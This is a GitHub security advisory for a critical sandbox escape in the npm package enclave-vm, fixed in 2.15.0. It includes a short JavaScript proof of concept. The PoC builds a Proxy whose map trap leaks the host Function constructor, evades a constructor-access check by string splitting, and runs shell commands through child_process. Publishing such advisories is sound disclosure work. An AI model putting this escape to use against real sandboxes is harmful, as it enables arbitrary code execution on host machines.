---
id: "ghsa-6mpw-63xj-mghh"
title: "GHSA-6mpw-63xj-mghh: Enclave: Sandbox Escape - return-value sanitizer leaks host callback via Proxy .map()"
aliases:
  - "GHSA-6mpw-63xj-mghh"
  - "CVE-2026-85283"
order: 79738790
ghsa:
  id: "GHSA-6mpw-63xj-mghh"
  severity: "CRITICAL"
  published: "2026-12-09T19:28:04Z"
  modified: "2026-12-09T19:28:05Z"
  ecosystems:
    - "npm"
  packages:
    - "enclave-vm"
  cwes:
    - "CWE-693"
    - "CWE-94"
---

# GHSA-6mpw-63xj-mghh: Enclave: Sandbox Escape - return-value sanitizer leaks host callback via Proxy .map()

| Field | Value |
| --- | --- |
| Advisory | GHSA-6mpw-63xj-mghh |
| Aliases | CVE-2026-85283 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` |
| Weaknesses | [CWE-693](https://cwe.mitre.org/data/definitions/693.html), [CWE-94](https://cwe.mitre.org/data/definitions/94.html) |
| Published | 2026-12-09T19:28:04Z |
| Modified | 2026-12-09T19:28:05Z |
| Reviewed by GitHub | 2026-12-09T19:28:04Z |
| Published by NVD | 2026-12-08T17:17:43Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | enclave-vm | introduced 0, fixed 2.15.0 |  |

## Details

##### Summary

https://github.com/agentfront/enclave/blob/05915178eec54180dbb96079f31f074b3168d49f/libs/core/src/value-sanitizer.ts#L158-L165

`sanitizeValue`, in its array branch, calls `.map()` with a host callback on an untrusted return value -> the attacker Proxy's `map` trap reads the host callback's `.constructor` (host `Function`) to generate code, achieving RCE.

##### PoC

```js
const g = this;
const k = ['con','struc','tor'].join(''); // constructor (NO_CONSTRUCTOR_ACCESS bypass)
return new (g[['Pr','oxy'].join('')])([], { // Proxy([], handler); Array.isArray -> true
  get: (t, key) => key === 'map'
      ? (cb) => cb[k]('return process')().getBuiltinModule('node:child_process').execSync('echo pwned; id').toString()
      : undefined
});
```

image

## References

- WEB: <https://github.com/agentfront/enclave/security/advisories/GHSA-6mpw-63xj-mghh>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-85283>
- WEB: <https://github.com/agentfront/enclave/pull/71>
- WEB: <https://github.com/agentfront/enclave/commit/5fcc188cbbb2c5953154eb560a508d4a8414c0f7>
- PACKAGE: <https://github.com/agentfront/enclave>
- WEB: <https://github.com/agentfront/enclave/releases/tag/v2.15.0>
